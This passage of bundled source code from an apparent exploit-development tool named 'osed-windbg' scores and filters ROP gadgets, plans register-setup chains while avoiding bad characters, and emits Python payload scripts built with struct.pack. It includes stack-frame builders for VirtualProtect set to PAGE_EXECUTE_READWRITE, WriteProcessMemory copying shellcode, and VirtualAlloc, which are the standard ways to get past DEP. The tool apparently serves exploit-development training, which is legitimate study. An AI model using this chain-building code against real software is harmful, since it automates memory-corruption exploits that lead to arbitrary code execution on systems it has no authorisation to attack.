      score -= penalty;
      addReason(reasons, "long-gadget", "longer gadget", evidence, -penalty);
    }
    if (unsupportedCount > 0) {
      const penalty = unsupportedCount * 30;
      score -= penalty;
      addReason(reasons, "unknown-semantics", "unsupported instructions reduce confidence", evidence, -penalty);
    }
    if (memoryWrites > 0) {
      const penalty = memoryWrites * 35;
      score -= penalty;
      addReason(reasons, "memory-write", "memory writes are expensive and risky", evidence, -penalty);
    }
    if (memoryReads > 0) {
      const penalty = memoryReads * 10;
      score -= penalty;
      addReason(reasons, "memory-read", "memory reads add side effects", evidence, -penalty);
    }
    if (flowTransfers > 0 || hasCategory(categories, "FLOW_TRANSFER")) {
      const penalty = 55;
      score -= penalty;
      addReason(reasons, "flow-transfer", "explicit control-flow transfer", evidence, -penalty);
    }
    if (hasCategory(categories, "STACK_PIVOT")) {
      const penalty = 25;
      score -= penalty;
      addReason(reasons, "stack-pivot", "stack pivot candidates are deprioritized by default", evidence, -penalty);
    }
    if (stackWrites && !hasCategory(categories, "STACK_PIVOT")) {
      const penalty = 15;
      score -= penalty;
      addReason(reasons, "stack-write", "writes to ESP without a pivot classification", evidence, -penalty);
    }
    if (semantic.summary.writes.values.exact.size === 1 && semantic.summary.writes.values.exact.has("eax")) {
      score += 5;
      addReason(reasons, "simple-register-load", "simple single-register write", evidence, 5);
    }
    if (categories.includes("LOAD_REGISTER") || categories.includes("ZERO_REGISTER") || categories.includes("MOVE_REGISTER")) {
      score += 10;
      addReason(reasons, "register-primitive", "simple register primitive", evidence, 10);
    }
    if (semantic.summary.memoryWrites.values.unknown || semantic.summary.memoryReads.values.unknown) {
      score -= 10;
      addReason(reasons, "unknown-memory", "unknown memory effects reduce confidence", evidence, -10);
    }
    return {
      score,
      scoreReasons: reasons
    };
  }

  // src/rop/query.ts
  function normalizeRegisters(registers) {
    return (registers != null ? registers : []).map((register2) => register2.trim().toLowerCase()).filter((register2) => register2.length > 0);
  }
  function normalizeKinds(values) {
    if (values === void 0) {
      return [];
    }
    return Array.isArray(values) ? values : [values];
  }
  function fieldSupportsAll(field, expected) {
    if (expected.length === 0) {
      return true;
    }
    if (!field || field.values.unknown) {
      return false;
    }
    for (const value of expected) {
      if (!field.values.exact.has(value) && !field.values.conservative.has(value)) {
        return false;
      }
    }
    return true;
  }
  function fieldExcludesAll(field, forbidden) {
    if (forbidden.length === 0) {
      return true;
    }
    if (!field || field.values.unknown) {
      return false;
    }
    for (const value of forbidden) {
      if (field.values.exact.has(value) || field.values.conservative.has(value)) {
        return false;
      }
    }
    return true;
  }
  function fieldMatchesAny(field, expected) {
    if (expected.length === 0) {
      return true;
    }
    if (!field || field.values.unknown) {
      return false;
    }
    for (const value of expected) {
      if (field.values.exact.has(value) || field.values.conservative.has(value)) {
        return true;
      }
    }
    return false;
  }
  function hasKnownValues(field) {
    return !!field && !field.values.unknown && (field.values.exact.size > 0 || field.values.conservative.size > 0);
  }
  function isDefinitelyEmpty(field) {
    return !!field && !field.values.unknown && field.values.exact.size === 0 && field.values.conservative.size === 0;
  }
  function matchesStackDelta(field, expected) {
    return fieldMatchesAny(field, expected);
  }
  var CAPABILITY_ALIASES = {
    ARITHMETIC: [
      "REGISTER_ADD",
      "REGISTER_SUB",
      "REGISTER_XOR",
      "REGISTER_ADC",
      "REGISTER_SBB",
      "REGISTER_OR",
      "REGISTER_AND",
      "REGISTER_NOT",
      "REGISTER_NEGATE",
      "REGISTER_INCREMENT",
      "REGISTER_DECREMENT"
    ]
  };
  function matchesCapability(gadget, expected) {
    if (expected.length === 0) {
      return true;
    }
    const expanded = /* @__PURE__ */ new Set();
    for (const item of expected) {
      const upper = item.trim().toUpperCase();
      const aliases = CAPABILITY_ALIASES[upper];
      if (aliases) {
        for (const a of aliases) expanded.add(a);
      } else {
        expanded.add(upper);
      }
    }
    return gadget.capabilities.some((capability2) => expanded.has(capability2.kind));
  }
  function matchesTerminator(gadget, expected) {
    if (expected.length === 0) {
      return true;
    }
    return fieldMatchesAny(gadget.semanticSummary.summary.flowEffects, expected);
  }
  function matchesExecutableOnly(gadget) {
    return gadget.locations.some((location) => location.executable !== "UNKNOWN");
  }
  function isIdentityTransform(register2, expr) {
    return !!expr && expr.kind === "affine" && expr.base === register2 && expr.offset.kind === "constant" && expr.offset.value === 0;
  }
  function matchesPreserves(gadget, registers) {
    if (registers.length === 0) {
      return true;
    }
    const transforms = gadget.semanticSummary.summary.registerTransforms;
    return registers.every((register2) => isIdentityTransform(register2, transforms[register2]));
  }
  function normalizeTransformQuery(query) {
    var _a, _b;
    return {
      register: query.register.trim().toLowerCase(),
      base: (_a = query.base) == null ? void 0 : _a.trim().toLowerCase(),
      offset: query.offset,
      offsetRegister: (_b = query.offsetRegister) == null ? void 0 : _b.trim().toLowerCase(),
      constant: query.constant,
      fromMemory: query.fromMemory
    };
  }
  function matchesTransform(expr, query) {
    if (!expr) {
      return false;
    }
    if (query.constant !== void 0) {
      if (expr.kind !== "constant" || expr.value !== query.constant) {
        return false;
      }
    }
    if (query.fromMemory !== void 0 && expr.kind === "memory" !== query.fromMemory) {
      return false;
    }
    const wantsAffine = query.base !== void 0 || query.offset !== void 0 || query.offsetRegister !== void 0;
    if (wantsAffine) {
      if (expr.kind !== "affine") {
        return false;
      }
      if (query.base !== void 0 && expr.base !== query.base) {
        return false;
      }
      if (query.offset !== void 0 && (expr.offset.kind !== "constant" || expr.offset.value !== query.offset)) {
        return false;
      }
      if (query.offsetRegister !== void 0 && (expr.offset.kind !== "register" || expr.offset.register !== query.offsetRegister)) {
        return false;
      }
    }
    return true;
  }
  function matchesTransforms(gadget, queries) {
    if (queries.length === 0) {
      return true;
    }
    const transforms = gadget.semanticSummary.summary.registerTransforms;
    return queries.every((query) => matchesTransform(transforms[query.register], query));
  }
  function queryRopGadgets(gadgets, query) {
    var _a, _b, _c;
    const reads = normalizeRegisters(query.reads);
    const writes2 = normalizeRegisters(query.writes);
    const preserves = normalizeRegisters(query.preserves);
    const preservesThroughout = normalizeRegisters(query.preservesThroughout);
    const transforms = ((_a = query.transforms) != null ? _a : []).map(normalizeTransformQuery);
    const stackDelta = normalizeKinds(query.stackDelta);
    const capabilities = normalizeKinds(query.capability);
    const terminators = normalizeKinds(query.terminator);
    const memoryReads = (_b = query.memoryReads) != null ? _b : query.memoryRead;
    const memoryWrites = (_c = query.memoryWrites) != null ? _c : query.memoryWrite;
    return gadgets.filter((gadget) => {
      if (query.executableOnly && !matchesExecutableOnly(gadget)) {
        return false;
      }
      if (!fieldSupportsAll(gadget.semanticSummary.summary.reads, reads)) {
        return false;
      }
      if (!fieldSupportsAll(gadget.semanticSummary.summary.writes, writes2)) {
        return false;
      }
      if (!matchesPreserves(gadget, preserves)) {
        return false;
      }
      if (!fieldExcludesAll(gadget.semanticSummary.summary.writes, preservesThroughout)) {
        return false;
      }
      if (!matchesTransforms(gadget, transforms)) {
        return false;
      }
      if (!matchesStackDelta(gadget.semanticSummary.summary.stackDelta, stackDelta)) {
        return false;
      }
      if (!matchesCapability(gadget, capabilities)) {
        return false;
      }
      if (!matchesTerminator(gadget, terminators)) {
        return false;
      }
      if (memoryReads !== void 0) {
        const field = gadget.semanticSummary.summary.memoryReads;
        if (memoryReads ? !hasKnownValues(field) : !isDefinitelyEmpty(field)) {
          return false;
        }
      }
      if (memoryWrites !== void 0) {
        const field = gadget.semanticSummary.summary.memoryWrites;
        if (memoryWrites ? !hasKnownValues(field) : !isDefinitelyEmpty(field)) {
          return false;
        }
      }
      return true;
    });
  }
  function summarizeCapabilities(index) {
    var _a, _b, _c, _d, _e;
    const counts = /* @__PURE__ */ new Map();
    for (const gadget of index.gadgets) {
      for (const capability2 of gadget.capabilities) {
        const key2 = [capability2.kind, (_a = capability2.register) != null ? _a : "", (_b = capability2.targetRegister) != null ? _b : ""].join(":");
        const existing = (_e = counts.get(key2)) != null ? _e : {
          kind: capability2.kind,
          register: (_c = capability2.register) != null ? _c : "",
          targetRegister: (_d = capability2.targetRegister) != null ? _d : "",
          count: 0
        };
        existing.count += 1;
        counts.set(key2, existing);
      }
    }
    return [...counts.values()].sort((left, right) => {
      if (left.kind !== right.kind) {
        return left.kind.localeCompare(right.kind);
      }
      if (left.register !== right.register) {
        return left.register.localeCompare(right.register);
      }
      return left.targetRegister.localeCompare(right.targetRegister);
    }).map((entry) => ({
      Kind: entry.kind,
      Register: entry.register || "",
      Target: entry.targetRegister || "",
      Count: entry.count.toString()
    }));
  }

  // src/rop/capabilities.ts
  function key(kind, register2, targetRegister) {
    return [kind, register2 != null ? register2 : "", targetRegister != null ? targetRegister : ""].join(":");
  }
  function push(map, capability2, gadget) {
    var _a;
    const k = key(capability2.kind, capability2.register, capability2.targetRegister);
    const existing = (_a = map.get(k)) != null ? _a : [];
    existing.push(gadget);
    map.set(k, existing);
  }
  function buildCapabilities(gadgets) {
    const capabilityMap = /* @__PURE__ */ new Map();
    for (const gadget of gadgets) {
      for (const capability2 of gadget.capabilities) {
        push(capabilityMap, capability2, gadget);
        if (capability2.kind === "MOVE_REGISTER" && capability2.targetRegister) {
          push(capabilityMap, __spreadProps(__spreadValues({}, capability2), { register: void 0 }), gadget);
        }
        if (capability2.kind === "EXCHANGE_REGISTER" && capability2.register) {
          push(capabilityMap, __spreadProps(__spreadValues({}, capability2), { targetRegister: void 0 }), gadget);
          if (capability2.targetRegister) {
            push(capabilityMap, {
              kind: capability2.kind,
              register: capability2.targetRegister,
              targetRegister: capability2.register,
              evidence: capability2.evidence
            }, gadget);
          }
        }
      }
    }
    return {
      gadgets,
      capabilityMap,
      loadRegister(register2) {
        var _a;
        return (_a = capabilityMap.get(key("LOAD_REGISTER", register2))) != null ? _a : [];
      },
      zeroRegister(register2) {
        var _a;
        return (_a = capabilityMap.get(key("ZERO_REGISTER", register2))) != null ? _a : [];
      },
      moveIntoRegister(register2) {
        var _a;
        return (_a = capabilityMap.get(key("MOVE_REGISTER", void 0, register2))) != null ? _a : [];
      },
      exchangeWithRegister(register2) {
        var _a;
        return (_a = capabilityMap.get(key("EXCHANGE_REGISTER", register2))) != null ? _a : [];
      },
      stackPivotCandidates() {
        var _a;
        return (_a = capabilityMap.get(key("STACK_PIVOT"))) != null ? _a : [];
      },
      memoryReadCandidates() {
        var _a;
        return (_a = capabilityMap.get(key("MEMORY_READ"))) != null ? _a : [];
      },
      memoryWriteCandidates() {
        var _a;
        return (_a = capabilityMap.get(key("MEMORY_WRITE"))) != null ? _a : [];
      },
      query(query) {
        return queryRopGadgets(gadgets, query);
      }
    };
  }
  function deriveCapabilities(semantic, categories) {
    const capabilities = [];
    const add = (capability2) => {
      const duplicate = capabilities.some((existing) => existing.kind === capability2.kind && existing.register === capability2.register && existing.targetRegister === capability2.targetRegister);
      if (!duplicate) {
        capabilities.push(capability2);
      }
    };
    const arch = "rsp" in semantic.summary.registerTransforms ? "x64" : "x86";
    const sp = arch === "x64" ? "rsp" : "esp";
    const isReg = (t) => arch === "x64" ? registerOperand(t, "x64") !== void 0 : /^[a-z]{3}$/.test(t);
    for (const step of semantic.instructionSemantics) {
      const text = step.instruction.normalizedText;
      const operands = step.instruction.operands.map((operand) => operand.trim().toLowerCase());
      if (step.instruction.mnemonic === "pop" && step.instruction.operands.length === 1 && operands[0] !== sp) {
        add({ kind: "LOAD_REGISTER", register: operands[0], evidence: [text] });
        add({ kind: "LOAD_CONSTANT", register: operands[0], evidence: [text] });
        add({ kind: "STACK_READ", register: operands[0], evidence: [text] });
      }
      if (step.instruction.mnemonic === "push" && operands.length === 1) {
        add({ kind: "STACK_WRITE", register: operands[0], evidence: [text] });
      }
      if (step.instruction.mnemonic === "pushad") {
        add({ kind: "DISPATCH_PUSHAD", evidence: [text] });
        add({ kind: "STACK_WRITE", evidence: [text] });
      }
      if (step.instruction.mnemonic === "ret") {
        add({ kind: "DISPATCH_RET", evidence: [text] });
      }
      if (step.instruction.mnemonic === "xor" && operands.length === 2) {
        add({ kind: "REGISTER_XOR", register: operands[0], targetRegister: operands[1], evidence: [text] });
        if (operands[0] === operands[1]) {
          add({ kind: "ZERO_REGISTER", register: operands[0], evidence: [text] });
          add({ kind: "REGISTER_ZERO", register: operands[0], evidence: [text] });
        }
      }
      if (step.instruction.mnemonic === "mov" && step.instruction.operands.length === 2) {
        const [left, right] = operands;
        if (isReg(left) && isReg(right) && left !== right) {
          add({ kind: "MOVE_REGISTER", register: left, targetRegister: right, evidence: [text] });
          add({ kind: "REGISTER_TRANSFER", register: left, targetRegister: right, evidence: [text] });
          if (left === sp || right === sp) {
            add({ kind: "STACK_COPY", register: left, targetRegister: right, evidence: [text] });
          }
        }
        if (left.includes("[") && !right.includes("[")) {
          add({ kind: "MEMORY_WRITE", register: right, evidence: [text] });
          add({ kind: "STORE_MEMORY", register: right, evidence: [text] });
        }
        if (!left.includes("[") && right.includes("[")) {
          add({ kind: "MEMORY_READ", register: left, evidence: [text] });
          add({ kind: "LOAD_MEMORY", register: left, evidence: [text] });
        }
      }
      if (step.instruction.mnemonic === "lea" && step.instruction.operands.length === 2) {
        const [destination, address] = operands;
        add({ kind: "REGISTER_LEA", register: destination, targetRegister: address, evidence: [text] });
      }
      if (step.instruction.mnemonic === "xchg" && step.instruction.operands.length === 2) {
        const [left, right] = operands;
        if (left.includes("[") || right.includes("[")) {
          const memory = left.includes("[") ? left : right;
          const register2 = left.includes("[") ? right : left;
          add({ kind: "MEMORY_READ", register: register2, evidence: [text] });
          add({ kind: "LOAD_MEMORY", register: register2, evidence: [text] });
          add({ kind: "MEMORY_WRITE", register: register2, evidence: [text] });
          add({ kind: "STORE_MEMORY", register: register2, evidence: [text] });
          continue;
        }
        if (left === sp || right === sp) {
          add({ kind: "STACK_PIVOT", evidence: [text] });
        }
        add({ kind: "EXCHANGE_REGISTER", register: left, targetRegister: right, evidence: [text] });
        add({ kind: "REGISTER_SWAP", register: left, targetRegister: right, evidence: [text] });
      }
      const unaryKind = {
        neg: "REGISTER_NEGATE",
        inc: "REGISTER_INCREMENT",
        dec: "REGISTER_DECREMENT",
        not: "REGISTER_NOT"
      };
      const unary = unaryKind[step.instruction.mnemonic];
      if (unary && operands.length === 1) {
        add({ kind: unary, register: operands[0], evidence: [text] });
      }
      const binaryKind = {
        add: "REGISTER_ADD",
        sub: "REGISTER_SUB",
        adc: "REGISTER_ADC",
        sbb: "REGISTER_SBB",
        or: "REGISTER_OR",
        and: "REGISTER_AND"
      };
      const binary = binaryKind[step.instruction.mnemonic];
      if (binary && operands.length === 2) {
        add({ kind: binary, register: operands[0], targetRegister: operands[1], evidence: [text] });
        if (operands[0] === sp) {
          add({ kind: "STACK_ADJUST", evidence: [text] });
        }
      }
      if (step.instruction.mnemonic === "call" && operands.length === 1) {
        add({
          kind: operands[0].includes("[") ? "DISPATCH_CALL_MEMORY" : "DISPATCH_CALL_REGISTER",
          register: operands[0].includes("[") ? void 0 : operands[0],
          evidence: [text]
        });
      }
      if (step.instruction.mnemonic === "jmp" && operands.length === 1) {
        if (operands[0].includes("[")) {
          add({ kind: "DISPATCH_JMP_MEMORY", evidence: [text] });
        } else {
          add({ kind: "DISPATCH_JMP_REGISTER", register: operands[0], evidence: [text] });
        }
      }
    }
    for (const register2 of canonicalRegisters(arch)) {
      if (register2 === sp) continue;
      const transform = semantic.summary.registerTransforms[register2];
      if ((transform == null ? void 0 : transform.kind) === "affine" && transform.base === sp && transform.offset.kind === "constant" && transform.offset.value === 0) {
        add({ kind: "STACK_POINTER_CAPTURE", register: register2, targetRegister: sp, evidence: ["balanced push esp / pop register"] });
      }
    }
    if (categories.includes("STACK_PIVOT")) {
      add({ kind: "STACK_PIVOT", evidence: ["category:STACK_PIVOT"] });
    }
    if (categories.includes("STACK_ADJUST")) {
      add({ kind: "STACK_ADJUST", evidence: ["category:STACK_ADJUST"] });
    }
    return capabilities;
  }

  // src/rop/chain.ts
  var stableAddressHint;
  function setStableAddressHint(hint) {
    stableAddressHint = hint;
  }
  function getStableAddressHint() {
    return stableAddressHint;
  }
  function isAddressStable(address) {
    return !stableAddressHint || stableAddressHint(address);
  }
  function gadgetStability(gadget) {
    const addr = firstKnownAddress(gadget);
    return addr !== void 0 && !isAddressStable(addr) ? 1 : 0;
  }
  function firstKnownAddress(gadget) {
    const known = gadget.locations.filter((entry) => entry.virtualAddress !== void 0);
    if (known.length === 0) return void 0;
    if (stableAddressHint) {
      const stable = known.find((entry) => stableAddressHint(BigInt(entry.virtualAddress)));
      if (stable) return BigInt(stable.virtualAddress);
    }
    const location = known[0];
    return (location == null ? void 0 : location.virtualAddress) !== void 0 ? BigInt(location.virtualAddress) : void 0;
  }
  function retImmBytes(gadget) {
    const last = gadget.instructions[gadget.instructions.length - 1];
    if (!last || last.mnemonic !== "ret") return -1;
    if (last.operands.length === 0) return 0;
    const text = last.operands[0].trim();
    const value = text.startsWith("0x") ? parseInt(text, 16) : parseInt(text, 10);
    return Number.isFinite(value) && value >= 0 ? value : -1;
  }
  function retImmPadding(retImm) {
    if (retImm <= 0) return [];
    const padWords = retImm / 4;
    const steps = [];
    for (let i = 0; i < padWords; i++) {
      steps.push({ kind: "value", value: 1094795585, comment: `padding (ret ${retImm} compensation)` });
    }
    return steps;
  }
  function fixRetImmPadding(steps) {
    const isPad = (s) => s.kind === "value" && typeof s.comment === "string" && s.comment.startsWith("padding (ret ");
    const out = [];
    let i = 0;
    while (i < steps.length) {
      if (isPad(steps[i])) {
        const run = [];
        while (i < steps.length && isPad(steps[i])) run.push(steps[i++]);
        if (i < steps.length && steps[i].kind === "gadget") {
          out.push(steps[i++]);
          out.push(...run);
        } else {
          out.push(...run);
        }
      } else {
        out.push(steps[i++]);
      }
    }
    return out;
  }
  function isSinglePopRetLike(gadget, register2) {
    if (gadget.instructions.length !== 2) return false;
    const [pop, ret] = gadget.instructions;
    return pop.mnemonic === "pop" && pop.operands.length === 1 && pop.operands[0].trim().toLowerCase() === register2 && ret.mnemonic === "ret";
  }
  function selectPopGadget(index, register2) {
    const candidates2 = index.loadRegister(register2).filter((g) => isSinglePopRetLike(g, register2) && firstKnownAddress(g) !== void 0);
    const plainRet = candidates2.filter((g) => retImmBytes(g) === 0).sort((a, b) => gadgetStability(a) - gadgetStability(b) || b.score - a.score)[0];
    if (plainRet) return { gadget: plainRet, retImm: 0 };
    const withImm = candidates2.filter((g) => retImmBytes(g) > 0).sort((a, b) => {
      const stab = gadgetStability(a) - gadgetStability(b);
      if (stab !== 0) return stab;
      const diff = retImmBytes(a) - retImmBytes(b);
      return diff !== 0 ? diff : b.score - a.score;
    })[0];
    if (withImm) return { gadget: withImm, retImm: retImmBytes(withImm) };
    return void 0;
  }
  function isZeroRetLike(gadget, register2) {
    if (gadget.instructions.length !== 2) return false;
    const [xor, ret] = gadget.instructions;
    return xor.mnemonic === "xor" && xor.operands.length === 2 && xor.operands[0].trim().toLowerCase() === register2 && xor.operands[1].trim().toLowerCase() === register2 && ret.mnemonic === "ret";
  }
  function selectZeroGadget(index, register2) {
    const candidates2 = index.zeroRegister(register2).filter((g) => isZeroRetLike(g, register2) && firstKnownAddress(g) !== void 0);
    const plainRet = candidates2.filter((g) => retImmBytes(g) === 0).sort((a, b) => b.score - a.score)[0];
    if (plainRet) return { gadget: plainRet, retImm: 0 };
    const withImm = candidates2.filter((g) => retImmBytes(g) > 0).sort((a, b) => {
      const diff = retImmBytes(a) - retImmBytes(b);
      return diff !== 0 ? diff : b.score - a.score;
    })[0];
    if (withImm) return { gadget: withImm, retImm: retImmBytes(withImm) };
    return void 0;
  }
  function popSequenceInfo(gadget) {
    const instructions = gadget.instructions;
    if (instructions.length < 2) return void 0;
    const imm = retImmBytes(gadget);
    if (imm < 0) return void 0;
    const registers = [];
    for (let index = 0; index < instructions.length - 1; index += 1) {
      const step = instructions[index];
      if (step.mnemonic !== "pop" || step.operands.length !== 1) return void 0;
      registers.push(step.operands[0].trim().toLowerCase());
    }
    return { registers, retImm: imm };
  }
  function valueComment(register2, value) {
    return `${register2} = 0x${(value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`;
  }
  function planRegisterSetup(index, targets, badchars = [], valueSolver) {
    const steps = [];
    const satisfied = [];
    const unsatisfied = [];
    const remaining = /* @__PURE__ */ new Map();
    const order = [];
    for (const target of targets) {
      const register2 = target.register.trim().toLowerCase();
      if (!remaining.has(register2)) {
        order.push(register2);
      }
      remaining.set(register2, target.value >>> 0);
    }
    for (const register2 of order) {
      if (remaining.get(register2) !== 0) {
        continue;
      }
      const selection = selectZeroGadget(index, register2);
      if (selection) {
        const retSuffix = selection.retImm > 0 ? ` ${selection.retImm}` : "";
        steps.push({ kind: "gadget", address: firstKnownAddress(selection.gadget), comment: `xor ${register2}, ${register2} ; ret${retSuffix} (${register2} = 0)` });
        steps.push(...retImmPadding(selection.retImm));
        satisfied.push(register2);
        remaining.delete(register2);
      }
    }
    const popSequences = index.gadgets.map((gadget) => ({ gadget, info: popSequenceInfo(gadget) })).filter((entry) => entry.info !== void 0 && entry.info.registers.length >= 2 && firstKnownAddress(entry.gadget) !== void 0);
    let progressed = true;
    while (progressed) {
      progressed = false;
      let best;
      for (const candidate of popSequences) {
        const { registers } = candidate.info;
        const distinct = new Set(registers).size === registers.length;
        if (!distinct || !registers.every((register2) => remaining.has(register2))) {
          continue;
        }
        if (!best || candidate.info.retImm < best.info.retImm || candidate.info.retImm === best.info.retImm && registers.length > best.info.registers.length || candidate.info.retImm === best.info.retImm && registers.length === best.info.registers.length && candidate.gadget.score > best.gadget.score) {
          best = candidate;
        }
      }
      if (best) {
        const retSuffix = best.info.retImm > 0 ? ` ${best.info.retImm}` : "";
        steps.push({ kind: "gadget", address: firstKnownAddress(best.gadget), comment: `${best.info.registers.map((register2) => `pop ${register2}`).join(" ; ")} ; ret${retSuffix}` });
        for (const register2 of best.info.registers) {
          const value = remaining.get(register2) >>> 0;
          steps.push({ kind: "value", value, comment: valueComment(register2, value) });
          satisfied.push(register2);
          remaining.delete(register2);
        }
        steps.push(...retImmPadding(best.info.retImm));
        progressed = true;
      }
    }
    for (const register2 of order) {
      if (!remaining.has(register2)) {
        continue;
      }
      const selection = selectPopGadget(index, register2);
      if (!selection) {
        const reason = index.loadRegister(register2).length > 0 ? "only multi-pop or address-less load gadgets available" : "no pop gadget found for register";
        unsatisfied.push({ register: register2, reason });
        remaining.delete(register2);
        continue;
      }
      const value = remaining.get(register2) >>> 0;
      const retSuffix = selection.retImm > 0 ? ` ${selection.retImm}` : "";
      steps.push({ kind: "gadget", address: firstKnownAddress(selection.gadget), comment: `pop ${register2} ; ret${retSuffix}` });
      steps.push({ kind: "value", value, comment: valueComment(register2, value) });
      steps.push(...retImmPadding(selection.retImm));
      satisfied.push(register2);
      remaining.delete(register2);
    }
    if (valueSolver && unsatisfied.length > 0) {
      const resolved = [];
      for (let i = 0; i < unsatisfied.length; i++) {
        const { register: register2 } = unsatisfied[i];
        const target = targets.find((t) => t.register.toLowerCase() === register2.toLowerCase());
        if (!target) continue;
        const recipe = valueSolver(index, register2, target.value, badchars);
        if (recipe) {
          steps.push(...recipe.steps);
          satisfied.push(register2);
          resolved.push(i);
        }
      }
      for (let j = resolved.length - 1; j >= 0; j--) {
        unsatisfied.splice(resolved[j], 1);
      }
    }
    return { steps, satisfied, unsatisfied, stackBytes: steps.length * 4 };
  }
  function hex32(value) {
    const asBig = typeof value === "bigint" ? value : BigInt(value >>> 0);
    return `0x${asBig.toString(16).toUpperCase().padStart(8, "0")}`;
  }
  function hexWord(value, pointerSize = 4) {
    if (pointerSize === 4) return hex32(value);
    const asBig = typeof value === "bigint" ? BigInt.asUintN(64, value) : BigInt.asUintN(64, BigInt(Math.trunc(value)));
    return `0x${asBig.toString(16).toUpperCase().padStart(16, "0")}`;
  }
  function packFormat(pointerSize = 4) {
    return pointerSize === 8 ? "<Q" : "<I";
  }
  function formatChainPython(plan, pointerSize = 4) {
    var _a, _b;
    const fmt = packFormat(pointerSize);
    const lines = ["from struct import pack", 'rop = b""'];
    for (const step of plan.steps) {
      const word = step.kind === "gadget" ? hexWord(step.address, pointerSize) : (_b = step.placeholder) != null ? _b : hexWord((_a = step.valueBig) != null ? _a : step.value, pointerSize);
      lines.push(`rop += pack("${fmt}", ${word})  # ${step.comment}`);
    }
    return lines;
  }
  function formatEmitPython(emit, pointerSize = 4) {
    const lines = [
      `# Gadget assignment for plan ${emit.planId}: ${emit.strategy} / ${emit.shape}`,
      `# Generated by osed-windbg`,
      "",
      "from struct import pack",
      "",
      "# --- Gadget addresses ---"
    ];
    for (const g of emit.gadgets) {
      const name = g.capability.toLowerCase().replace(/_/g, "_");
      lines.push(`${name} = ${hexWord(g.address, pointerSize)}  # ${g.sequence} [${g.module}]`);
    }
    return lines;
  }
  function formatSynthesisPython(synth, pointerSize = 4) {
    var _a, _b;
    const lines = [
      `# Stack layout for plan ${synth.planId}: ${synth.strategy} / ${synth.shape}`,
      `# Entry path: ${synth.entryPath}`,
      `# Status: ${synth.status}`
    ];
    if (synth.placeholders.length > 0) {
      lines.push(`# TODO: resolve placeholders: ${synth.placeholders.join(", ")}`);
    }
    for (const v of synth.violations) {
      lines.push(`# WARNING: ${v}`);
    }
    lines.push("");
    lines.push("from struct import pack");
    lines.push('payload = b""');
    const fmt = packFormat(pointerSize);
    for (const slot of synth.slots) {
      const word = slot.step.kind === "gadget" ? hexWord(slot.step.address, pointerSize) : (_b = slot.step.placeholder) != null ? _b : hexWord((_a = slot.step.valueBig) != null ? _a : slot.step.value, pointerSize);
      const offsetLabel = slot.offset < 0 ? `${slot.offset}` : `+${slot.offset}`;
      lines.push(`payload += pack("${fmt}", ${word})  # [${offsetLabel}] ${slot.role}: ${slot.step.comment}`);
    }
    return lines;
  }
  function formatExportPython(emit, synth, pointerSize = 4) {
    const lines = [
      "#!/usr/bin/env python3",
      `# osed-windbg ROP export \u2014 plan ${emit.planId}: ${emit.strategy} / ${emit.shape}`,
      "#"
    ];
    if (synth) {
      lines.push(...formatSynthesisPython(synth, pointerSize));
    } else {
      lines.push(...formatEmitPython(emit, pointerSize));
      lines.push("");
      lines.push("# Run rop.synthesize() to get the full stack layout.");
    }
    lines.push("");
    return lines;
  }
  function uniqueBytes2(values) {
    const seen = /* @__PURE__ */ new Set();
    for (const value of values != null ? values : []) {
      if (Number.isInteger(value) && value >= 0 && value <= 255) {
        seen.add(value & 255);
      }
    }
    return [...seen].sort((a, b) => a - b);
  }
  function badcharHits(value, badchars) {
    if (badchars.length === 0) {
      return [];
    }
    const bad = new Set(badchars);
    const hits = [];
    const word = value >>> 0;
    for (let offset = 0; offset < 4; offset += 1) {
      const byte = word >>> offset * 8 & 255;
      if (bad.has(byte) && !hits.includes(byte)) {
        hits.push(byte);
      }
    }
    return hits;
  }
  function byteList(bytes) {
    return bytes.map((byte) => `0x${byte.toString(16).toUpperCase().padStart(2, "0")}`).join(", ");
  }
  function planFlatStdcallFrame(entries, badchars) {
    const normalizedBadchars = uniqueBytes2(badchars);
    const placeholders = /* @__PURE__ */ new Set();
    const badcharViolations = [];
    const warnings = [];
    const steps = entries.map((entry) => {
      if (entry.value === void 0) {
        placeholders.add(entry.placeholder);
        warnings.push(`${entry.placeholder}: placeholder value must be checked against badchars after resolution.`);
        return { kind: "value", placeholder: entry.placeholder, comment: entry.comment };
      }
      const value = entry.value >>> 0;
      const hits = badcharHits(value, normalizedBadchars);
      if (hits.length > 0) {
        badcharViolations.push(`${entry.comment}: ${hex32(value)} contains badchar byte(s) ${byteList(hits)} in little-endian form.`);
      }
      return { kind: "value", value, comment: entry.comment };
    });
    return {
      steps,
      placeholders: [...placeholders],
      badcharViolations,
      warnings: [...warnings, ...badcharViolations],
      badchars: normalizedBadchars,
      stackBytes: steps.length * 4
    };
  }
  function planVirtualProtectFrame(params = {}) {
    var _a, _b;
    return planFlatStdcallFrame([
      { value: params.virtualProtect, placeholder: "VIRTUALPROTECT", comment: "ret target: VirtualProtect" },
      { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after VirtualProtect" },
      { value: params.lpAddress, placeholder: "LP_ADDRESS", comment: "lpAddress" },
      { value: (_a = params.dwSize) != null ? _a : 513, placeholder: "DW_SIZE", comment: "dwSize" },
      { value: (_b = params.flNewProtect) != null ? _b : 64, placeholder: "FL_NEW_PROTECT", comment: "flNewProtect = PAGE_EXECUTE_READWRITE" },
      { value: params.writable, placeholder: "WRITABLE", comment: "lpflOldProtect (writable dummy)" }
    ], params.badchars);
  }
  function planWriteProcessMemoryFrame(params = {}) {
    var _a;
    return planFlatStdcallFrame([
      { value: params.writeProcessMemory, placeholder: "WRITEPROCESSMEMORY", comment: "ret target: WriteProcessMemory" },
      { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after WriteProcessMemory" },
      { value: (_a = params.hProcess) != null ? _a : 4294967295, placeholder: "HPROCESS", comment: "hProcess = GetCurrentProcess() pseudo-handle" },
      { value: params.lpBaseAddress, placeholder: "LP_BASE_ADDRESS", comment: "lpBaseAddress (executable destination)" },
      { value: params.lpBuffer, placeholder: "LP_BUFFER", comment: "lpBuffer (source shellcode)" },
      { value: params.nSize, placeholder: "NSIZE", comment: "nSize" },
      { value: params.writable, placeholder: "WRITABLE", comment: "lpNumberOfBytesWritten (writable dummy)" }
    ], params.badchars);
  }
  function planVirtualAllocFrame(params = {}) {
    var _a, _b, _c;
    return planFlatStdcallFrame([
      { value: params.virtualAlloc, placeholder: "VIRTUALALLOC", comment: "ret target: VirtualAlloc" },
      { value: params.returnAddress, placeholder: "RETURN_ADDR", comment: "return address after VirtualAlloc" },
      { value: params.lpAddress, placeholder: "LP_ADDRESS", comment: "lpAddress" },
      { value: (_a = params.dwSize) != null ? _a : 513, placeholder: "DW_SIZE", comment: "dwSize" },
